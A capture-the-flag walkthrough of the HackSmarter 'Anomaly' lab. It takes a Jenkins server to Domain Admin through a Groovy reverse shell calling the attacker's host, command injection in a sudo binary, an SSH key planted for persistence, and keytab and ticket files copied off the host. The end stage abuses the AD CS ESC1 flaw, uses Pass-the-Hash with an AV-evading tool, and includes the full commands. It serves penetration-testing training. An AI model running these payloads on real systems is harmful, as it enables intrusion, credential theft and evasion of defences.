# Anomaly

> [!NOTE]
> - **Platform:** HackSmarter Labs
> - **Difficulty:** Medium
> - **OS:** Ubuntu Linux / Windows Server 2022
> - **Key Topics:** Jenkins RCE, Kerberos Keytab, AD CS ESC1/ESC4, Pass-the-Hash

### Overview

This engagement simulates an external attacker progressing from an initial foothold on a Linux server to full Domain Administrator privileges over an Active Directory environment. The attack path involves exploiting a misconfigured Jenkins instance, pivoting through Kerberos credentials stored on the Linux host, and ultimately abusing vulnerable Active Directory Certificate Services (AD CS) templates to compromise the domain.

**In-Scope Targets:**

- **Ubuntu Server (10.1.167.185)** - Initial foothold target
- **Domain Controller (10.1.111.50)** - Final target with active AV

## Reconnaissance

### Step 1: Ubuntu Server Enumeration

I started with a full port scan against the Ubuntu server using [Nmap](https://nmap.org/):

```bash
$ nmap -p- -T4 -sC -sV 10.1.167.185 -oN nmap_scan_ubuntu
```

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14
8080/tcp open  http    Jetty 10.0.20
|_http-title: Site doesn't have a title (text/html;charset=utf-8).
| http-robots.txt: 1 disallowed entry
|_/
```

**Key findings:**

- SSH on port 22
- Jetty web server on port 8080 (commonly used by Jenkins)

### Step 2: Domain Controller Enumeration

```bash
$ nmap -p- -T4 -sC -sV -Pn 10.1.111.50 -oN nmap_scan_DC
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: anomaly.hsm)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
636/tcp   open  ssl/ldap
3269/tcp  open  ssl/ldap
3389/tcp  open  ms-wbt-server (RDP)
9389/tcp  open  mc-nmf        .NET Message Framing
```

**Key findings from the scan:**

- Domain: `anomaly.hsm`
- Domain Controller hostname: `ANOMALY-DC`
- SMB signing enabled and required
- Standard AD ports exposed

## Initial Access - Jenkins RCE

### Step 3: Jenkins Default Credentials

Browsing to port 8080 on the Ubuntu server revealed a Jenkins login page. I tested default credentials and successfully authenticated with `admin:[REDACTED]`.

> [!TIP]
> **What is Jenkins?**
>
> Jenkins is an open-source automation server commonly used for CI/CD pipelines. When misconfigured with default credentials, attackers can leverage its Script Console to execute arbitrary code on the underlying server.

### Step 4: Exploiting the Script Console

After logging in, I navigated to **Manage Jenkins** and accessed the **Script Console**.

![Jenkins Manage page showing Script Console option](../assets/anomaly/jenkins-script-console.png)

The Script Console allows execution of arbitrary Groovy code. I used a Groovy reverse shell payload while running a netcat listener on my attack machine:

```bash
$ nc -nvlp 9001
```

```groovy
String host="10.200.26.123";
int port=9001;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){
    while(pi.available()>0)so.write(pi.read());
    while(pe.available()>0)so.write(pe.read());
    while(si.available()>0)po.write(si.read());
    so.flush();po.flush();Thread.sleep(50);
    try {p.exitValue();break;}catch (Exception e){}
};
p.destroy();s.close();
```

```text
listening on [any] 9001 ...
connect to [10.200.26.123] from (UNKNOWN) [10.1.167.185] 45432
```

```text
> whoami
jenkins
```

### Step 5: Shell Upgrade

I upgraded the basic shell to a fully interactive TTY:

```text
> python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Background the shell with `Ctrl+Z`, then:

```bash
$ stty raw -echo; fg
```

Press Enter twice, then:

```bash
$ export SHELL=/bin/bash
$ export TERM=xterm-256color
```

> [!TIP]
> **Why upgrade the shell?**
>
> A raw netcat shell lacks features like tab completion, command history, and proper signal handling. Upgrading to a PTY shell provides a more stable, interactive experience and prevents accidental disconnection from pressing `Ctrl+C`.

## Privilege Escalation - Ubuntu Server

### Step 6: Enumerating Sudo Privileges

```text
jenkins@ip-10-1-167-185:~$ sudo -l
User jenkins may run the following commands on ip-10-1-167-185:
    (ALL) NOPASSWD: /usr/bin/router_config
```

The `jenkins` user can run `/usr/bin/router_config` as root without a password.

### Step 7: Command Injection in router_config

The `router_config` binary is vulnerable to command injection. I exploited it by injecting a bash command:

```text
jenkins@ip-10-1-167-185:~$ sudo /usr/bin/router_config 'test; /bin/bash'
Welcome to Router Configuration Utility v1.2
Applying configuration...
Applying config from test
```

```text
# whoami
root
```

> [!TIP]
> **What is Command Injection?**
>
> Command injection occurs when user input is passed unsafely to a system shell. Here, the `router_config` binary likely uses the input in a command like `echo $input` without proper sanitization. The semicolon terminates the first command, and `/bin/bash` spawns a root shell.

**User flag** obtained from `/root/`.

### Step 8: Establishing Persistence

For easier access, I added my SSH public key to the root user's authorized_keys:

```text
# echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAbgzJ34oT7llfAY49W+qFJJ2JG7HSod9qQPr33tkwH6 kali@kali" >> /root/.ssh/authorized_keys
```

Now I could SSH directly as root:

```bash
$ ssh -i ~/.ssh/id_ed25519 root@10.1.167.185
root@ip-10-1-167-185:~#
```

## Lateral Movement - Kerberos Keytab Discovery

### Step 9: Locating Kerberos Keytabs

Since both machines are in scope and likely connected, I searched for Active Directory integration artifacts on the Ubuntu server.

```text
# find / -name "*keytab*" -ls 2>/dev/null
34876   4 -rw-r--r--   1 root root 80 Sep 21 22:36 /etc/krb5.keytab
```

> [!TIP]
> **What is a Kerberos Keytab?**
>
> A keytab file contains Kerberos principal names and their encrypted keys. When a Linux server is joined to Active Directory, keytab files are used for passwordless authentication. If compromised, attackers can use them to authenticate as the stored principal without knowing the password.

### Step 10: Extracting Principal Information

```text
# klist -k -t /etc/krb5.keytab
Keytab name: FILE:/etc/krb5.keytab
KVNO Timestamp         Principal
---- ----------------- --------------------------------------------------------
   0 01/01/70 00:00:00 Brandon_Boyd@ANOMALY.HSM
```

I found a keytab for the domain user `Brandon_Boyd`.

### Step 11: Obtaining a Kerberos Ticket

```text
# kinit Brandon_Boyd@ANOMALY.HSM -k -t /etc/krb5.keytab
# klist
Ticket cache: FILE:/tmp/krb5cc_0
Default principal: Brandon_Boyd@ANOMALY.HSM

Valid starting     Expires            Service principal
12/30/25 10:06:18  12/30/25 20:06:18  krbtgt/ANOMALY.HSM@ANOMALY.HSM
        renew until 12/31/25 10:06:18
```

I transferred the credential cache and keytab to my attack machine:

```text
# scp -P 2222 /tmp/krb5cc_0 kali@10.200.26.123:/tmp/
# scp -P 2222 /etc/krb5.keytab kali@10.200.26.123:/tmp/
```

### Step 12: Extracting Hashes from Keytab

Using `keytabextract.py` from [KeyTabExtract](https://github.com/sosdave/KeyTabExtract), I extracted the AES256 hash:

```bash
$ python3 keytabextract.py /tmp/krb5.keytab
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[+] Keytab File successfully imported.
        REALM : ANOMALY.HSM
        SERVICE PRINCIPAL : Brandon_Boyd/
        AES-256 HASH : [REDACTED]
```

## Domain Enumeration

### Step 13: Validating Kerberos Authentication

I set up my attack machine to use the stolen credential cache:

```bash
$ export KRB5CCNAME=/tmp/krb5cc_0
```

![Successful SMB authentication using Kerberos ticket](../assets/anomaly/kerberos-smb-auth.png)

### Step 14: User Enumeration via SMB

Using [NetExec](https://github.com/Pennyw0rth/NetExec) with Kerberos authentication, I enumerated domain users:

```bash
$ nxc smb 10.1.111.50 -u Brandon_Boyd --use-kcache --users
```

```text
-Username-         -Last PW Set-       -BadPW- -Description-
Administrator      2025-09-17 12:01:03 0       Built-in account for administering the computer/domain
Guest              <never>             0       Built-in account for guest access
krbtgt             2025-09-21 11:54:56 0       Key Distribution Center Service Account
Brandon_Boyd       2025-11-12 20:30:05 0       [REDACTED]
anna_molly         2025-11-12 20:29:16 0
```

The description field for `Brandon_Boyd` contained a password: `[REDACTED]`.

> [!TIP]
> **Why check user descriptions?**
>
> Administrators sometimes store passwords or sensitive notes in the description field of AD user accounts, assuming it is not visible to other users. However, by default, any authenticated domain user can read these fields via LDAP queries.

![User enumeration showing password in description field](../assets/anomaly/user-enum-password.png)

### Step 15: Credential Validation

```bash
$ nxc smb 10.1.111.50 -u Brandon_Boyd -p '[REDACTED]'
SMB   10.1.111.50   445   ANOMALY-DC   [+] anomaly.hsm\Brandon_Boyd:[REDACTED]
```

### Step 16: BloodHound Collection

I collected Active Directory data for [BloodHound](https://github.com/BloodHoundAD/BloodHound) analysis:

```bash
$ nxc ldap 10.1.111.50 -u Brandon_Boyd -p '[REDACTED]' --bloodhound --collection All --dns-server 10.1.111.50
```

[BloodHound](https://github.com/BloodHoundAD/BloodHound) analysis did not reveal any direct privilege escalation paths, so I pivoted to checking for AD CS vulnerabilities.

## Domain Privilege Escalation - AD CS Exploitation

### Step 17: Certificate Template Enumeration

Using [Certipy](https://github.com/ly4k/Certipy), I scanned for vulnerable certificate templates:

```bash
$ certipy find -u Brandon_Boyd@anomaly.hsm -p '[REDACTED]' -dc-ip 10.1.111.50 -vulnerable
```

> [!TIP]
> **What is AD CS (Active Directory Certificate Services)?**
>
> AD CS is Microsoft's PKI implementation that issues digital certificates for authentication, encryption, and code signing. Misconfigurations in certificate templates can allow attackers to request certificates for other users, including administrators, leading to domain compromise.

**Key findings from the Certipy output:**

```text
Certificate Templates
  Template Name                       : CertAdmin
  Client Authentication               : True
  Enrollee Supplies Subject           : True
  Certificate Name Flag               : EnrolleeSuppliesSubject

  Permissions
    Full Control Principals           : ANOMALY.HSM\Domain Computers
    Write Owner Principals            : ANOMALY.HSM\Domain Computers
    Write Dacl Principals             : ANOMALY.HSM\Domain Computers

  [!] Vulnerabilities
    ESC1 : Enrollee supplies subject and template allows client authentication.
    ESC4 : User has dangerous permissions.
```

> [!TIP]
> **What are ESC1 and ESC4?**
>
> - **ESC1**: A certificate template allows the enrollee to specify an arbitrary Subject Alternative Name (SAN). This means an attacker can request a certificate for any user, including Domain Admins.
> - **ESC4**: Users have write permissions over the certificate template itself, allowing modification of template properties to enable further attacks.

The `CertAdmin` template is vulnerable, and `Domain Computers` have the necessary permissions to exploit it.

### Step 18: Checking Machine Account Quota

Using [NetExec](https://github.com/Pennyw0rth/NetExec):

```bash
$ nxc ldap 10.1.111.50 -u Brandon_Boyd -p '[REDACTED]' -M maq
MAQ   10.1.111.50   389   ANOMALY-DC   MachineAccountQuota: 10
```

> [!TIP]
> **What is Machine Account Quota (MAQ)?**
>
> By default, any authenticated domain user can add up to 10 computer accounts to the domain. This is controlled by the `ms-DS-MachineAccountQuota` attribute. Attackers exploit this to create computer accounts they fully control.

### Step 19: Adding a Computer Account

Using [Impacket](https://github.com/fortra/impacket):

```bash
$ impacket-addcomputer -computer-name 'BRANDON-PC$' -computer-pass 'Zerotrace123!' \
    ANOMALY.HSM/Brandon_Boyd:'[REDACTED]' -dc-ip 10.1.111.50
[*] Successfully added machine account BRANDON-PC$ with password Zerotrace123!.
```

Verification:

```bash
$ nxc smb 10.1.111.50 -u 'BRANDON-PC$' -p 'Zerotrace123!'
SMB   10.1.111.50   445   ANOMALY-DC   [+] anomaly.hsm\BRANDON-PC$:Zerotrace123!
```

### Step 20: Certificate Request for Domain Admin

Using [Certipy](https://github.com/ly4k/Certipy), I first attempted to impersonate the Administrator account, but authentication failed (likely disabled or restricted):

```bash
$ certipy req -u 'BRANDON-PC$@ANOMALY.HSM' -p 'Zerotrace123!' \
    -dc-ip 10.1.111.50 -target 'ANOMALY-DC.anomaly.hsm' \
    -ca 'anomaly-ANOMALY-DC-CA-2' -template CertAdmin \
    -upn 'administrator@anomaly.hsm' -sid 'S-1-5-21-1496966362-3320961333-4044918980-500'
```

```bash
$ certipy auth -pfx administrator.pfx -dc-ip 10.1.111.50
[-] Got error while trying to request TGT: KDC_ERR_CLIENT_REVOKED
```

The `KDC_ERR_CLIENT_REVOKED` error indicates the Administrator account is disabled or locked.

### Step 21: Finding Alternative Domain Admin

Using [BloodHound](https://github.com/BloodHoundAD/BloodHound), I identified another Domain Admin: `anna_molly`.

![BloodHound showing anna_molly as Domain Admin with SID](../assets/anomaly/bloodhound-anna-molly.png)

### Step 22: Requesting Certificate as anna_molly

Using [Certipy](https://github.com/ly4k/Certipy):

```bash
$ certipy req -u 'BRANDON-PC$@ANOMALY.HSM' -p 'Zerotrace123!' \
    -dc-ip 10.1.111.50 -target 'ANOMALY-DC.anomaly.hsm' \
    -ca 'anomaly-ANOMALY-DC-CA-2' -template CertAdmin \
    -upn 'anna_molly@anomaly.hsm' -sid 'S-1-5-21-1496966362-3320961333-4044918980-1105'

[*] Successfully requested certificate
[*] Got certificate with UPN 'anna_molly@anomaly.hsm'
[*] Wrote certificate and private key to 'anna_molly.pfx'
```

### Step 23: Authenticating and Extracting Hash

```bash
$ certipy auth -pfx anna_molly.pfx -dc-ip 10.1.111.50
[*] Got TGT
[*] Saving credential cache to 'anna_molly.ccache'
[*] Got hash for 'anna_molly@anomaly.hsm': aad3b435b51404eeaad3b435b51404ee:[REDACTED]
```

> [!TIP]
> **What is UnPAC-the-Hash?**
>
> When authenticating with a certificate via PKINIT, Certipy can recover the user's NTLM hash from the PAC (Privilege Attribute Certificate) in the TGT. This technique is called UnPAC-the-hash and allows Pass-the-Hash attacks.

![NetExec confirming Pwn3d status with anna_molly hash](../assets/anomaly/netexec-pwned.png)

## Domain Controller Access - AV Evasion

### Step 24: Using wmiexec2 for Evasion

Since the Domain Controller has active antivirus, I used [wmiexec2](https://github.com/ice-wzl/wmiexec2), an obfuscated version of wmiexec designed to evade detection.

> [!TIP]
> **Why wmiexec2?**
>
> Standard tools like psexec or wmiexec have well-known signatures that most AV solutions detect. [wmiexec2](https://github.com/ice-wzl/wmiexec2) uses obfuscation techniques to bypass these detections while maintaining the same functionality.

**Tool:** [wmiexec2 on GitHub](https://github.com/ice-wzl/wmiexec2)

```bash
$ python3 wmiexec2.py anomaly.hsm/anna_molly@10.1.111.50 \
    -hashes aad3b435b51404eeaad3b435b51404ee:[REDACTED]

[*] SMBv3.0 dialect used
[*] Launching wmiexec2
C:\>
```

## Root Flag

```text
C:\> cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop> type root.txt
[FLAG REDACTED]
```

## Key Takeaways

1. **Default credentials** on Jenkins provided initial access - always change default passwords
2. **Kerberos keytabs** on Linux servers joined to AD can expose domain credentials
3. **Passwords in description fields** are a common misconfiguration that LDAP queries can reveal
4. **AD CS misconfigurations** (ESC1/ESC4) remain a critical path to domain compromise
5. **Machine Account Quota** defaults (10) allow any authenticated user to add computer accounts
6. **AV evasion** tools like wmiexec2 can bypass endpoint protection when standard tools are blocked

## Tools Used

- [Nmap](https://nmap.org/) - Network scanning
- [NetExec (nxc)](https://github.com/Pennyw0rth/NetExec) - SMB/LDAP enumeration
- [Certipy](https://github.com/ly4k/Certipy) - AD CS enumeration and exploitation
- [Impacket](https://github.com/fortra/impacket) - addcomputer.py for machine account creation
- [BloodHound](https://github.com/BloodHoundAD/BloodHound) - Active Directory attack path analysis
- [KeyTabExtract](https://github.com/sosdave/KeyTabExtract) - Kerberos keytab hash extraction
- [wmiexec2](https://github.com/ice-wzl/wmiexec2) - AV-evasive WMI execution

## Attack Path Summary

```text
Jenkins (Default Creds: admin:[REDACTED])
         |
         v
Groovy RCE --> jenkins user shell
         |
         v
sudo router_config --> Command Injection --> root on Ubuntu
         |
         v
Kerberos Keytab --> Brandon_Boyd credentials
         |
         v
User Description Field --> Brandon_Boyd password
         |
         v
AD CS ESC1 (CertAdmin template) + Machine Account Quota
         |
         v
Add Computer Account --> Request cert as anna_molly (Domain Admin)
         |
         v
UnPAC-the-Hash --> anna_molly NTLM hash
         |
         v
Pass-the-Hash (wmiexec2 for AV evasion) --> Domain Controller
```

*Walkthrough by Zerotrace | HackSmarter Labs*
